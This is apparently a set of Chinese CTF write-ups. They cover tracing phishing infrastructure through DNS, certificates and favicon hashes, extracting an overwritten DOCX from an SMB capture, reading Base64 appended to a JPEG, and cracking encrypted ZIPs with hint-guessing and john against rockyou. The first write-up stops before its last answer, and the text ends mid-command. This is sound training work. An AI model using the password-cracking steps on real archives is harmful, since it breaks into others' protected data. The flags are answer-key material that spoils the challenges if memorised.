题目给的材料是一封被网关拦下的冒充 OA 通知的信，加一份 2024-10-30 的离线情报快照：被动 DNS、证书透明度、whois、favicon，再配一个双击就能开的本地查询页 intel-portal.html。要做的是从邮件里的落地链接出发，用 NS、证书 SAN、子域、favicon 模板一层层往外扩，把同一批人注册的域名邻居认出来，最后用 favicon 的原始字节算指纹，落到具体主机。五问分别是落地域名、同 NS 邻居中注册最早的、与钓鱼域同处一张证书 SAN 的独立域名、该邻居证书里的接口子域、以及同 favicon 模板的主机加指纹。

先看邮件本身，判断它想把收件人送去哪里。

```shell
$ file case/phish.eml
case/phish.eml: news or mail, Unicode text, UTF-8 text, with CRLF line terminators
$ grep -o 'href="[^"]*"' case/phish.eml
href="https://portal.secure-login-cn.com/v2/login"
```

href 只有一处，正文那句“您的 OA 账号将于今日 23:59 停用”后面挂的就是它。链接主机是 portal.secure-login-cn.com，/v2/login 只是落地页路径，问题只要域名。

再把头拆开，确认这封信不是从内部系统发出的。

```shell
$ head -6 case/phish.eml
From: "OA-服务中心" <notice@secure-login-cn.com>
To: ops.zhang@corp.local
Subject: =?UTF-8?B?44CQ57Sn5oCl44CR5oKo55qEIE9BIOi0puWPt+WwhuS6juS7iuaXpeWBnOeUqO+8jOivt+eri+WNs+mqjOivgQ==?=
Date: Sun, 03 Nov 2024 21:47:12 +0800
Message-ID: <20241103214712.9f2c1a7e@secure-login-cn.com>
MIME-Version: 1.0
```

主题那串 base64 解出来是“您的 OA 账号将于今日停用，请立即验证”，前面还带一个紧急标记，和正文话术完全对得上。发件人是 notice@secure-login-cn.com，回信地址就落在钓鱼域上。

```shell
$ sed -n '9,20p' case/phish.eml
Received: from mail.secure-login-cn.com (mail.secure-login-cn.com [198.51.100.23])
        by mx.corp.local (Postfix) with ESMTPS id 4A9C2F1B3D
        for <ops.zhang@corp.local>; Sun, 3 Nov 2024 21:47:14 +0800 (CST)
Received: from localhost (localhost [127.0.0.1])
        by mail.secure-login-cn.com (Postfix) with ESMTP id 7C1E90A2
Authentication-Results: mx.corp.local;
        spf=fail (sender IP is 198.51.100.23) smtp.mailfrom=secure-login-cn.com;
        dkim=none; dmarc=fail action=quarantine header.from=secure-login-cn.com
```

投递 IP 是 198.51.100.23，SPF 直接 fail，DKIM 没签，DMARC 落到 quarantine，网关就是靠这三条把它拦下来的。X-Mailer 是 PHPMailer 6.1.7，说明发信端是脚本搭的，不是正经邮件系统。信里唯一能往下走的线索就是那个链接主机。

#### 第一问：邮件最终指向的域名

portal.secure-login-cn.com 这个名字得先在被动 DNS 里站得住，不能凭链接就下结论。直接查这个主机有没有独立解析记录。

```shell
$ grep 'portal' case/pdns.csv
portal.secure-login-cn.com,A,198.51.100.23,2024-08-12,2024-10-30
```

A 记录 2024-08-12 首次出现，比根域 secure-login-cn.com 的 2024-08-11 晚一天，像是主站搭好之后才补的登录入口，IP 和发信服务器同一个 198.51.100.23，一台机器同时当邮件服务器和钓鱼落地页。答案就是 ​`flag{portal.secure-login-cn.com}`。

#### 第二问：同 NS 邻居里注册最早的那个

思路是拿钓鱼域的权威 NS 去反查，凡是把同一个 NS 当权威服务器的域，基本出自同一批人。先只挑 NS 记录出来。

```shell
$ awk -F, 'NR==1||$2=="NS"' case/pdns.csv
domain,record_type,value,first_seen,last_seen
secure-login-cn.com,NS,ns1.bulletproof-dns.net,2024-08-11,2024-10-30
cdn-update-metrics.com,NS,ns1.bulletproof-dns.net,2024-08-11,2024-10-30
metrics-sync.net,NS,ns1.bulletproof-dns.net,2024-08-09,2024-10-30
sync.metrics-sync.net,NS,ns1.edge-dns.cc,2024-08-10,2024-10-30
update-cdn.top,NS,ns1.edge-dns.cc,2024-06-02,2024-10-30
webmail-cn.com,NS,ns1.edge-dns.cc,2024-03-15,2024-10-30
```

ns1.bulletproof-dns.net 下面挂着三个域：secure-login-cn.com、cdn-update-metrics.com、metrics-sync.net。sync.metrics-sync.net 名字看着像 metrics-sync.net 的子域，可它自己有一条 NS 记录，走的是 ns1.edge-dns.cc，说明它是单独注册的域，不是主域下的主机，这一点第三问还要用。去掉钓鱼域本身，邻居剩 cdn-update-metrics.com 和 metrics-sync.net 两个。

再看注册时间定谁最早。

```shell
$ python3 -c "
import json
for w in json.load(open('case/whois.json'))['domains']:
    print(w['domain'], w['created'], w['registrar'], w['registrant_email'])
"
secure-login-cn.com 2024-08-11 NameSilo ops@metrics-sync.net
cdn-update-metrics.com 2024-08-11 NameSilo ops@metrics-sync.net
metrics-sync.net 2024-08-09 NameSilo ops@metrics-sync.net
sync.metrics-sync.net 2024-08-10 Njalla dns@edge-dns.cc
update-cdn.top 2024-06-02 Njalla reg@edge-dns.cc
webmail-cn.com 2024-03-15 Alibaba Cloud admin@webmail-cn.com
```

三个 bulletproof-dns 域里，metrics-sync.net 是 2024-08-09，比另外两个早两天。更要紧的是这三个域的注册邮箱全是 ops@metrics-sync.net，同一伙人直接把联系信箱写进了 whois，这比时间戳更硬。答案是 ​`flag{metrics-sync.net}`。

#### 第三问：与钓鱼域同处一张证书 SAN 的独立域名

证书透明度快照里有五张证书，把每张的 CN 和 SAN 打出来，看哪张同时包含钓鱼域和一个不属于它的独立域名。

```shell
$ python3 -c "
import json
for c in json.load(open('case/certificates.json'))['certificates']:
    print(c['cn'],'|',','.join(c['san']),'|',c['not_before'],c['serial'])
"
secure-login-cn.com | secure-login-cn.com,portal.secure-login-cn.com,www.secure-login-cn.com | 2024-08-11 0x3a7f19c2e8b40d15
cdn-update-metrics.com | cdn-update-metrics.com,secure-login-cn.com | 2024-08-12 0x71c0aa93d2e51f07
metrics-sync.net | metrics-sync.net,www.metrics-sync.net,api.metrics-sync.net | 2024-08-10 0x5b93e7012af4c6d8
update-cdn.top | update-cdn.top | 2024-06-03 0x2c81f4b9a7063e1d
webmail-cn.com | webmail-cn.com,mail.webmail-cn.com | 2024-03-16 0x9d6e33c1f0a24b72
```

第一张是钓鱼域自己的正经多域名证书，SAN 三项全是自己的名字。第二张 CN 是 cdn-update-metrics.com，SAN 却把 secure-login-cn.com 也塞了进去，序列号 0x71c0aa93d2e51f07，签发者 Let's Encrypt R3。签一张证书同时覆盖两个域，签发方得能过两个域的验证，等于承认这两个域同主。剩下三张要么只有自身，要么只有自己的 mail 子域，没有跨域。所以答案是 ​`flag{cdn-update-metrics.com}`。

顺手对时间线，metrics-sync.net 那张证书 2024-08-10 就签了，比这张 2024-08-12 还早两天。先注册主域、再发证书、最后才补钓鱼落地页，顺序是连贯的。

#### 第四问：metrics-sync.net 证书里指向接口的子域

问题直接点名第二问那个域，那就只看 CN 为 metrics-sync.net 的那张。上一段输出已经把它列出来了：SAN 三项是 metrics-sync.net、www.metrics-sync.net、api.metrics-sync.net。自身和 www 是常规配置，多出来的 api 就是接口用的主机名。

去 pdns 里核实这个子域真的解析过，而且落在另一台机器上。

```shell
$ grep 'metrics-sync.net' case/pdns.csv
metrics-sync.net,A,198.51.100.23,2024-08-09,2024-10-30
metrics-sync.net,NS,ns1.bulletproof-dns.net,2024-08-09,2024-10-30
api.metrics-sync.net,A,198.51.100.44,2024-08-10,2024-10-30
sync.metrics-sync.net,A,198.51.100.61,2024-08-10,2024-10-30
sync.metrics-sync.net,NS,ns1.edge-dns.cc,2024-08-10,2024-10-30
```

api.metrics-sync.net 解析到 198.51.100.44，和主域的 198.51.100.23 不是同一台，符合接口单独部署的做法。同一份 pdns 里还有个 sync.metrics-sync.net 指到 198.51.100.61，但它有独立 NS，是单独注册的域，不在这张证书的 SAN 里，先记着留到最后一问。答案写 ​`flag{api.metrics-sync.net}`。

#### 第五问：favicon 同模板的主机与 mmh3 指纹

问题说第四问那个子域和某台主机用了同一套 favicon 模板，要给那台主机的域名和 favicon 原始字节的 mmh3，seed 取 0，输出 8 位小写十六进制。favicon 目录里没有 sync.metrics-sync.net.png，只有 api.metrics-sync.net.png，所以能直接算的原始字节只有 api 这张，另外六个是候选。

先确认这确实是 PNG，指纹要算文件字节本身，不是解码后的像素。

```shell
$ file case/favicon/api.metrics-sync.net.png case/favicon/cdn-update-metrics.com.png
case/favicon/api.metrics-sync.net.png: PNG image data, 32 x 32, 8-bit/color RGBA, non-interlaced
case/favicon/cdn-update-metrics.com.png: PNG image data, 32 x 32, 8-bit/color RGBA, non-interlaced
$ xxd -l 48 case/favicon/api.metrics-sync.net.png
00000000: 8950 4e47 0d0a 1a0a 0000 000d 4948 4452  .PNG........IHDR
00000010: 0000 0020 0000 0020 0806 0000 0073 7a7a  ... ... .....szz
00000020: f400 0000 c349 4441 5478 daed 97c1 0d80  .....IDATx......
```

IHDR 里宽高都是 0x20，即 32×32，和 file 的结论一致。文件头 89 50 4e 47 0d 0a 1a 0a 是标准 PNG 签名，后面紧跟 IHDR 块，没有被塞过别的东西。

```shell
$ ls -l case/favicon/api.metrics-sync.net.png
-rw-rw-rw- 1 root root 252 10月20日 18:15 case/favicon/api.metrics-sync.net.png
$ sha256sum case/favicon/api.metrics-sync.net.png
6ac268a02ef6bee5f580a52d4b96c04f10cad153c5e988a83b4e5882f7a6fd27  case/favicon/api.metrics-sync.net.png
```

252 字节，这个长度决定了哈希只走 63 轮四字节分块，252 mod 4 = 0，连尾部都不剩，最后只剩长度混合和 fmix32。为了不依赖网络也不装包，按参考实现手写一遍。

```python
import struct

def mmh3(data, seed=0):
    c1, c2 = 0xcc9e2d51, 0x1b873593
    h = seed
    n = len(data)
    for i in range(0, n // 4 * 4, 4):
        k = struct.unpack_from('<I', data, i)[0]
        k = (k * c1) & 0xffffffff
        k = ((k << 15) | (k >> 17)) & 0xffffffff
        k = (k * c2) & 0xffffffff
        h ^= k
        h = ((h << 13) | (h >> 19)) & 0xffffffff
        h = (h * 5 + 0xe6546b64) & 0xffffffff
    tail = data[n // 4 * 4:]
    k = 0
    for j, b in enumerate(tail):
        k |= b << (8 * j)
    if tail:
        k = (k * c1) & 0xffffffff
        k = ((k << 15) | (k >> 17)) & 0xffffffff
        k = (k * c2) & 0xffffffff
        h ^= k
    h ^= n
    h ^= h >> 16
    h = (h * 0x85ebca6b) & 0xffffffff
    h ^= h >> 13
    h = (h * 0xc2b2ae35) & 0xffffffff
    h ^= h >> 16
    return h

d = open('case/favicon/api.metrics-sync.net.png', 'rb').read()
print(len(d), '%08x' % mmh3(d))
```

跑出来是 252 和 87874a72。别急着信自己写的实现，先拿几个已知向量和现成的 mmh3 库对一遍，再让它算真文件。

```shell
$ python3 -c "import mmh3; print('%08x'%(mmh3.hash(b'foo')&0xffffffff), '%08x'%(mmh3.hash(b'hello')&0xffffffff))"
f6a5c420 248bfa47
$ python3 -c "
import mmh3
d=open('case/favicon/api.metrics-sync.net.png','rb').read()
print(mmh3.hash(d,0), '%08x'%(mmh3.hash(d,0)&0xffffffff))
"
-2021176718 87874a72
```

库返回的是有符号 int，-2021176718 转成无符号正好 87874a72，和自实现的输出一字不差，说明移位、掩码、尾部处理都没写错。为了确认自己没在别的图上算错，把七个 favicon 一起过一遍。

```shell
$ python3 - <<'EOF'
import struct, glob, os
def mmh3(data, seed=0):
    c1, c2 = 0xcc9e2d51, 0x1b873593
    h = seed; n = len(data)
    for i in range(0, n // 4 * 4, 4):
        k = struct.unpack_from('<I', data, i)[0]
        k = (k * c1) & 0xffffffff; k = ((k << 15) | (k >> 17)) & 0xffffffff; k = (k * c2) & 0xffffffff
        h ^= k; h = ((h << 13) | (h >> 19)) & 0xffffffff; h = (h * 5 + 0xe6546b64) & 0xffffffff
    tail = data[n // 4 * 4:]; k = 0
    for j, b in enumerate(tail): k |= b << (8 * j)
    if tail:
        k = (k * c1) & 0xffffffff; k = ((k << 15) | (k >> 17)) & 0xffffffff; k = (k * c2) & 0xffffffff; h ^= k
    h ^= n; h ^= h >> 16; h = (h * 0x85ebca6b) & 0xffffffff; h ^= h >> 13; h = (h * 0xc2b2ae35) & 0xffffffff; h ^= h >> 16
    return h
for p in sorted(glob.glob('case/favicon/*.png')):
    d = open(p, 'rb').read()
    print(os.path.basename(p), len(d), '%08x' % mmh3(d))
EOF
api.metrics-sync.net.png 252 87874a72
cdn-update-metrics.com.png 185 afb4f8c7
metrics-sync.net.png 137 9665626b
portal.secure-login-cn.com.png 225 2b0915fb
secure-login-cn.com.png 207 9b4fdd31
update-cdn.top.png 185 26f53926
webmail-cn.com.png 204 d93f29ae
```

api 那张是 87874a72，另外六张各不相同，没有一张和它撞。这说明包里唯一和它对得上的图不在这个目录里，得去查询页的 favicon 表里找。

### 沉默的少数派

没有扩展名的 ​`zip`​ 被 ​`file`​ 认成 ZIP，​`7z l -slt`​ 列出的五个 txt 全部标着 ​`Encrypted = +`​、​`Method = AES-256 Deflate`​，第一层是 ​`compression method=store`。

```shell
$ file zip
zip: Zip archive data, at least v1.0 to extract, compression method=store
$ 7z l -slt zip
Path = 附件/合并规则.txt
Size = 249
Packed Size = 228
CRC = 32C82CEC
Encrypted = +
Method = AES-256 Deflate
Path = 附件/备份1.txt
Size = 81
Packed Size = 109
CRC = 4A531554
Encrypted = +
Method = AES-256 Deflate
Path = 附件/备份2.txt
Size = 81
Packed Size = 109
CRC = 4A531554
Encrypted = +
Method = AES-256 Deflate
Path = 附件/备份3.txt
Size = 197
Packed Size = 176
CRC = 8B418FF0
Encrypted = +
Method = AES-256 Deflate
Path = 附件/案情备注.txt
Size = 584
Packed Size = 419
CRC = 46D41334
Encrypted = +
Method = AES-256 Deflate
```

AES-256 加密不是老式 ZipCrypto，​`bkcrack`​ 恢复内部密钥这条路不通，只能先找口令。​`zipinfo -v` 显示注释 22 字节，用 GBK 解出来是一句提示。

```shell
$ python3 -c 'import zipfile; z=zipfile.ZipFile("zip"); print(z.comment.decode("gbk"))'
与"证人"有关的英文单词
```

"证人"对应的英文是 ​`witness`​。用 ​`7z t` 试这个口令，五个文件都通过校验，口令确定。

```shell
$ 7z t -p'witness' zip
Everything is Ok
Folders: 1
Files: 5
Size:       1192
Compressed: 2431
```

执行 ​`7z x -y -p'witness' -oout zip`​ 解包到 ​`out/附件/`​。​`合并规则.txt`​ 写明副本冲突时取出现次数最多的内容；​`案情备注.txt`​ 说明伪造者只改两份就能让假内容成为多数，没被改的那份被整体反转且多包了一层，要先还原方向再逐层解开。备份1 和备份2 内容完全一致，CRC 都是 ​`4A531554`​；备份3 CRC 为 ​`8B418FF0`​、大小 ​`197`​，是原始记录。备份3 的 Base64 串以 ​`=` 开头，填充符跑到了最前面，符合整体反转。

把备份3 整体倒序后做 Base64 解码，得到十六进制串；再把十六进制按字节还原为 UTF-8，得到原始供词中的 flag。备份1/2 解出的 ​`flag{M4j0r1ty_1s_th3_truth}` 是伪造多数对应的诱饵。完整提取脚本如下，从零跑一遍只输出 flag。

```python
import base64

s = open('out/附件/备份3.txt', encoding='utf-8').read().strip()
h = base64.b64decode(s[::-1]).decode()
t = bytes.fromhex(h).decode('utf-8')
print(t[t.index('flag{'):t.index('}') + 1])
```

flag{D1ss3nt_1s_th3_0nly_Pr00f}

‍

### 春秋笔痕

smb_evidence.pcapng 刚打开时只有 15 帧，协议层级里 ​`eth / ip / tcp / nbss / smb2`​ 下面挂着 10 帧 SMB2，其中两帧被 Wireshark 认成 ​`data`​，各 1701 字节左右。我先把文件从题目目录传到工作区，SHA-256 是 ​`ab745092dc43130146dd5c63af81b7fe86a2ee4ac8e5e3685b78b61fb2b3e977`。

```shell
$ file smb_evidence.pcapng && sha256sum smb_evidence.pcapng
smb_evidence.pcapng: pcap capture file, microsecond ts (little-endian) - version 2.4 (Ethernet, capture length 65535)
ab745092dc43130146dd5c63af81b7fe86a2ee4ac8e5e3685b78b61fb2b3e977  smb_evidence.pcapng
$ tshark -r smb_evidence.pcapng -q -z io,phs
===================================================================
Protocol Hierarchy Statistics
Filter: 

frame                                    frames:15 bytes:5034
  eth                                    frames:15 bytes:5034
    ip                                   frames:15 bytes:5034
      tcp                                frames:15 bytes:5034
        nbss                             frames:10 bytes:4764
          smb2                           frames:10 bytes:4764
            data                         frames:2 bytes:3402
```

SMB2 字段列出来以后，文件名反复是 ​`archive.docx`​。第 8 帧和第 10 帧都是 ​`Write Request`​，​`Off:0`​，长度分别是 ​`Len:1525`​ 和 ​`Len:1537`​，两次都写同一个文件。第 12 帧 ​`Close Request` 之后没有别的传输，后面只剩 FIN。

```shell
$ tshark -r smb_evidence.pcapng -T fields -e frame.number -e ip.src -e ip.dst -e tcp.srcport -e tcp.dstport -e smb2.cmd -e smb2.filename -e smb2.nt_status -e data.len -E header=y -E separator='|'
frame.number|ip.src|ip.dst|tcp.srcport|tcp.dstport|smb2.cmd|smb2.filename|smb2.nt_status|data.len
1|192.168.1.100|192.168.1.10|44500|445||||
5|192.168.1.10|192.168.1.100|445|44500|0||0x00000000|
6|192.168.1.100|192.168.1.10|44500|445|5|||
7|192.168.1.10|192.168.1.100|445|44500|5|archive.docx|0x00000000|
8|192.168.1.100|192.168.1.10|44500|445|9|archive.docx||1525
9|192.168.1.10|192.168.1.100|445|44500|9||0x00000000|
10|192.168.1.100|192.168.1.10|44500|445|9|archive.docx||1537
11|192.168.1.10|192.168.1.100|445|44500|9||0x00000000|
12|192.168.1.100|192.168.1.10|44500|445|6|archive.docx||
13|192.168.1.10|192.168.1.100|445|44500|6||0x00000000|
```

`tshark --export-objects smb`​ 导出的是最后留下的那份，​`1537`​ 字节，头四个字节 ​`504b0304`​，是 ZIP/DOCX。直接手工定位 ZIP local header 后解压，里面的 ​`word/document.xml` 是“永徽三年，盐铁使奏请增开漕运三道……时人谓之善政”，没有 flag。

```shell
$ mkdir -p extracted && tshark -r smb_evidence.pcapng --export-objects smb,extracted
    8   0.003751 192.168.1.100 → 192.168.1.10 SMB2 1695 Write Request Len:1525 Off:0, File: archive.docx
   10   0.004752 192.168.1.100 → 192.168.1.10 SMB2 1707 Write Request Len:1537 Off:0, File: archive.docx
$ find extracted -maxdepth 2 -type f -printf '%p %s bytes
'
extracted/%5carchive.docx 1537 bytes
```

两次写入都从偏移 ​`0`​ 开始，所以旧内容不会留在文件尾部。关键要看第一帧里 payload 自己带没带完整 DOCX。​`data.data`​ 导出后，​`write1.bin`​ 是 ​`1525`​ 字节，​`write2.bin`​ 是 ​`1537`​ 字节，两个都是 ​`504b0304` 开头，而且各自都能按 ZIP local header 解开，CRC 对得上。

```shell
$ python3 - <<'PY'
import subprocess, binascii, pathlib
for fr,name in [(8,'write1.bin'),(10,'write2.bin')]:
    out=subprocess.check_output(['tshark','-r','smb_evidence.pcapng','-Y',f'frame.number=={fr}','-T','fields','-e','data.data'],stderr=subprocess.DEVNULL).decode().strip()
    h=''.join(out.splitlines()).replace(':','').replace(' ','')
    b=binascii.unhexlify(h)
    pathlib.Path(name).write_bytes(b)
    print(name,len(b),b[:8].hex())
PY
write1.bin 1525 504b030414000000
write2.bin 1537 504b030414000000
$ sha256sum write1.bin write2.bin 'extracted/%5carchive.docx'
569e1b327e03086e0232eee2bbb21ef214ced1ced69afd5a6ce424c5b71db069  write1.bin
6c1357975d59666442c9a323c44054679bc93f1783901310e65d63b40629cef9  write2.bin
6c1357975d59666442c9a323c44054679bc93f1783901310e65d63b40629cef9  extracted/%5carchive.docx
```

逐项解 ZIP 时，第一份的 ​`word/document.xml`​ 是 ​`541`​ 字节，CRC ​`0x82225421`​；第二份是 ​`551`​ 字节，CRC ​`0x3b045e7d`。长度和 CRC 都不同，说明这是两份真实文档，不是同一段数据的截断。

```shell
$ python3 - <<'PY'
from pathlib import Path
import struct, zlib
for fn in ['write1.bin','write2.bin']:
    b=Path(fn).read_bytes()
    off=0
    while True:
        i=b.find(b'PK\x03\x04',off)
        if i<0: break
        _,ver,flag,method,tm,dt,crc,csize,usize,nlen,elen=struct.unpack_from('<IHHHHHIIIHH',b,i)
        name=b[i+30:i+30+nlen]
        data=b[i+30+nlen+elen:i+30+nlen+elen+csize]
        raw=zlib.decompress(data,-15) if method==8 else data
        print(fn,name,'csize',csize,'usize',usize,'crc',hex(crc),'ok',hex(zlib.crc32(raw)&0xffffffff))
        off=i+30+nlen+elen+csize
PY
write1.bin b'[Content_Types].xml' csize 266 usize 557 crc 0x128ae3d3 ok 0x128ae3d3
write1.bin b'_rels/.rels' csize 214 usize 450 crc 0x1af6f615 ok 0x1af6f615
write1.bin b'word/document.xml' csize 379 usize 541 crc 0x82225421 ok 0x82225421
write1.bin b'docProps/core.xml' csize 212 usize 335 crc 0x3e950835 ok 0x3e950835
write2.bin b'[Content_Types].xml' csize 266 usize 557 crc 0x128ae3d3 ok 0x128ae3d3
write2.bin b'_rels/.rels' csize 214 usize 450 crc 0x1af6f615 ok 0x1af6f615
write2.bin b'word/document.xml' csize 391 usize 551 crc 0x3b045e7d ok 0x3b045e7d
write2.bin b'docProps/core.xml' csize 212 usize 335 crc 0x3e950835 ok 0x3e950835
```

把第一份的 ​`word/document.xml` 打出来，校勘记里直接写着 flag。

```text
<w:p><w:r><w:t>馆藏底档载：是年漕运仍循旧例，未增开新渠，度支未增其赋。校勘记：flag{overwritten_but_not_erased}</w:t></w:r></w:p>
```

完整脚本从 ​`smb_evidence.pcapng`​ 开始，按帧导出两次写入的 ​`data.data`，再按 ZIP local header 解出每个条目，找到含 flag 的 XML 后打印 flag。

```python
import subprocess, binascii, re, zipfile, io
from pathlib import Path

def dump(prefix, b):
    Path(prefix).write_bytes(b)
    try:
        z = zipfile.ZipFile(io.BytesIO(b))
    except Exception:
        return False
    for name in z.namelist():
        data = z.read(name)
        if b'flag{' in data:
            m = re.search(rb'flag\{[^}]+\}', data)
            if m:
                print(m.group().decode())
                return True
    return False

for frame in (8, 10):
    out = subprocess.check_output(
        ['tshark','-r','smb_evidence.pcapng','-Y',f'frame.number=={frame}','-T','fields','-e','data.data'],
        stderr=subprocess.DEVNULL).decode(errors='replace')
    h = ''.join(line.strip() for line in out.splitlines() if line.strip()).replace(':','').replace(' ','')
    if dump(f'write_frame_{frame}.bin', binascii.unhexlify(h)):
        break
```

flag{overwritten_but_not_erased}

### 画框之外

把 wallpaper.png 传进工作区，​`file`​ 认出它是 JPEG image data，JFIF standard 1.02，尺寸 ​`2358x1318`​，和扩展名 ​`.png` 对不上。既然格式对不上，按真实格式继续看，用 PIL 再确认一次。

```shell
$ file wallpaper.png
wallpaper.png: JPEG image data, JFIF standard 1.02, aspect ratio, density 1x1, segment length 16, baseline, precision 8, 2358x1318, components 3
```

PIL 打开看到的格式是 JPEG，模式 RGB，​`im.info` 里只有 jfif 版本和密度，没有 EXIF 或注释段。元数据里没东西，那就看可见字符串。

```shell
$ python3 -c "from PIL import Image; im=Image.open('wallpaper.png'); print(im.format, im.size, im.mode); print(im.info)"
JPEG (2358, 1318) RGB
{'jfif': 258, 'jfif_version': (1, 2), 'jfif_unit': 0, 'jfif_density': (1, 1)}
```

`strings`​ 按最小长度 ​`6` 捞可见串，grep flag、polar、ctf、key、hint 这些词，没有任何输出。明文字符串这条路不通，flag 应该在更隐蔽的位置，比如文件尾部追加的数据。

```shell
$ strings -a -n 6 wallpaper.png | grep -iE 'flag|polar|ctf|password|secret|key|hint' | head -50
```

用 Python 读完整文件，扫 JPEG 段结构并找结束标记 ​`FF D9`​。文件总长 ​`1187901`​ 字节，​`FF D9`​ 在偏移 ​`1187855`​，后面还有 ​`44`​ 字节。段标记从 ​`0xe0`​ 到 ​`0xda`​ 都是标准 JPEG 结构，没有藏东西的段，注意力转到那 ​`44` 字节尾部数据。

```shell
$ python3 << 'EOF'
f = open('wallpaper.png','rb').read()
print('File size:', len(f))
print('First 16 bytes:', f[:16].hex())
print('Last 64 bytes:', f[-64:].hex())
eoi = f.rfind(b'\xff\xd9')
print('EOI at offset:', eoi, 'trailing bytes:', len(f)-eoi-2)
pos=2
markers=[]
while pos < len(f)-1:
    if f[pos] != 0xFF:
        pos += 1
        continue
    m = f[pos+1]
    if m in (0xd8,0xd9) or 0xd0 <= m <= 0xd7:
        markers.append((hex(m),pos,0))
        pos += 2
    elif m == 0xda:
        markers.append((hex(m),pos,0))
        break
    else:
        if pos+4 <= len(f):
            seglen = struct.unpack('>H',f[pos+2:pos+4])[0]
            markers.append((hex(m),pos,seglen))
            pos += 2+seglen
        else:
            break
for mk, off, ln in markers:
    print(f'  Marker {mk} @ {off}, len={ln}')
EOF
File size: 1187901
First 16 bytes: ffd8ffe000104a464946000102000001
Last 64 bytes: 16b1c31af4489028fc854b45140828a28a00ffd95a6d78685a3374774d57357258327778626a4e7a5832497a655442755a46393061444e665a6e493062544e39
EOI at offset: 1187855 trailing bytes: 44
  Marker 0xe0 @ 2, len=16
  Marker 0xdb @ 20, len=67
  Marker 0xdb @ 89, len=67
  Marker 0xc0 @ 158, len=17
  Marker 0xc4 @ 177, len=31
  Marker 0xc4 @ 210, len=181
  Marker 0xc4 @ 393, len=31
  Marker 0xc4 @ 426, len=181
  Marker 0xda @ 609, len=0
```

末尾 64 字节里 ​`ffd9`​ 之后的部分全是 Base64 字符集里的字符。取 ​`EOI+2` 开始的全部尾部字节直接解码，不用补等号就得到 flag。

```shell
$ python3 << 'EOF'
import base64
f = open('wallpaper.png','rb').read()
eoi = f.rfind(b'\xff\xd9')
trailing = f[eoi+2:]
print('Raw trailing:', trailing)
s = trailing.decode('utf-8', errors='replace')
dec = base64.b64decode(s)
print(dec)
EOF
Raw trailing: b'ZmxhZ3twMW5rX2wxbjNzX2IzeTBuZF90aDNfZnI0bTN9'
b'flag{p1nk_l1n3s_b3y0nd_th3_fr4m3}'
```

flag{p1nk_l1n3s_b3y0nd_th3_fr4m3}

### 静默解析器

打开 ​`zip`​，中央目录列出 ​`selfcheck.txt`​ 和 ​`readme.txt`​，两项都是 ​`encrypted`​，​`compression method: none (stored)`​。同目录 ​`txt` 里真正影响判断的只有“报告里非 ASCII 的字符，比你以为的多”和“渲染结果不是证据”这两句，所以先把原始字节留住，不按渲染结果下结论。

在题目目录列文件，再读 ​`txt`，确认附件只有一个加密压缩包和一份说明。相关回显只有两项大小和两条提示，后续都围绕“看不见的字符”走。

```shell
$ Get-ChildItem -Force -Recurse -File -LiteralPath 'H:\2026CTF\PolarCTF网络安全2026秋冬季个人挑战赛\MISC\静默解析器' | Select-Object FullName,Length,LastWriteTime | Format-Table -AutoSize

FullName                                                           Length LastWriteTime
--------                                                           ------ ------------
H:\2026CTF\PolarCTF网络安全2026秋冬季个人挑战赛\MISC\静默解析器\txt    449 2026-12-12 18:33:14
H:\2026CTF\PolarCTF网络安全2026秋冬季个人挑战赛\MISC\静默解析器\zip   1250 2026-12-12 18:33:09
$ Get-Content -Raw -LiteralPath 'H:\2026CTF\PolarCTF网络安全2026秋冬季个人挑战赛\MISC\静默解析器\txt'
· 你看得见的，不一定是你读到的。
· 报告里非 ASCII 的字符，比你以为的多。
```

`Format-Hex`​ 看到 ​`50 4b 03 04`​，这是 ZIP 本地文件头，开头附近的 ​`01 08` 也说明条目带加密标志。判断这个包需要先拿密码，而不是直接解文本。

```shell
$ Format-Hex -LiteralPath 'H:\2026CTF\PolarCTF网络安全2026秋冬季个人挑战赛\MISC\静默解析器\zip' | Select-Object -First 8 | Format-Table -AutoSize

   Label:H:\2026CTF\PolarCTF网络安全2026秋冬季个人挑战赛\MISC\静默解析器\zip

          Offset Bytes                                                Ascii
          ------ ------                                                -----
0000000000000000 50 4B 03 04 14 00 01 08 00 00 00 00 00 00 28 FD       PK..........(y
0000000000000010 E6 27 4F 03 00 00 43 03 00 00 0D 00 00 00 73 65       ..'O...C......se
0000000000000020 6C 66 63 68 65 63 6B 2E 74 78 74                      lfcheck.txt
```

把 ​`zip`​ 原样传到 Linux 工作区为 ​`silent-parser.zip`​ 后，指纹是 ​`8e3c64ce9f0bd35d5964f9de69ade8c8846e1d5ce1a9d24f0b2a22440a30d914`​。​`file`​ 和 ​`unzip -l`​ 显示是 stored 模式，两个文件未压缩大小分别是 ​`835`​ 和 ​`171`​ 字节；裸解时两个条目都返回 ​`unable to get password`。

```shell
$ set -eu
$ sha256sum silent-parser.zip
8e3c64ce9f0bd35d5964f9de69ade8c8846e1d5ce1a9d24f0b2a22440a30d914  silent-parser.zip
$ file silent-parser.zip
silent-parser.zip: Zip archive data, at least v2.0 to extract, compression method=store
$ unzip -l silent-parser.zip
Archive:  silent-parser.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
      835  1980-00-00 00:00   selfcheck.txt
      171  1980-00-00 00:00   readme.txt
---------                     -------
     1006                     2 files
$ rm -rf silent-parser-extracted
$ mkdir silent-parser-extracted
$ unzip -o silent-parser.zip -d silent-parser-extracted
Archive:  silent-parser.zip
   skipping: selfcheck.txt           unable to get password
   skipping: readme.txt              unable to get password
```

`zipinfo -v`​ 把加密状态落到了具体条目上。​`selfcheck.txt`​ 的 CRC 是 ​`27e6fd28`​，压缩后 ​`847`​ 字节；​`readme.txt`​ 的 CRC 是 ​`ab75cb70`​，压缩后 ​`183`​ 字节，两项都写着 ​`file security status: encrypted`。这排除了“文件扩展名骗人”的方向，下一步只处理 ZIP 密码。

```shell
$ zipinfo -v silent-parser.zip | sed -n '1,180p'
Central directory entry #1:
  selfcheck.txt

  compression method:                             none (stored)
  file security status:                           encrypted
  32-bit CRC value (hex):                         27e6fd28
  compressed size:                                847 bytes
  uncompressed size:                              835 bytes

Central directory entry #2:
  readme.txt

  compression method:                             none (stored)
  file security status:                           encrypted
  32-bit CRC value (hex):                         ab75cb70
  compressed size:                                183 bytes
  uncompressed size:                              171 bytes
```

直接把整个包交给 ​`zip2john`​ 得到的复合哈希没有解开，​`john`​ 停在 ​`Crash recovery file is locked: /root/.john/john.rec`​。改成 ​`zip2john -o selfcheck.txt`​ 只取单个文件哈希，再用 ​`rockyou.txt`​ 跑 PKZIP，命中明文 ​`silent`。

```shell
$ cd zipcrack
$ zip2john -o selfcheck.txt ../silent-parser.zip > self.john
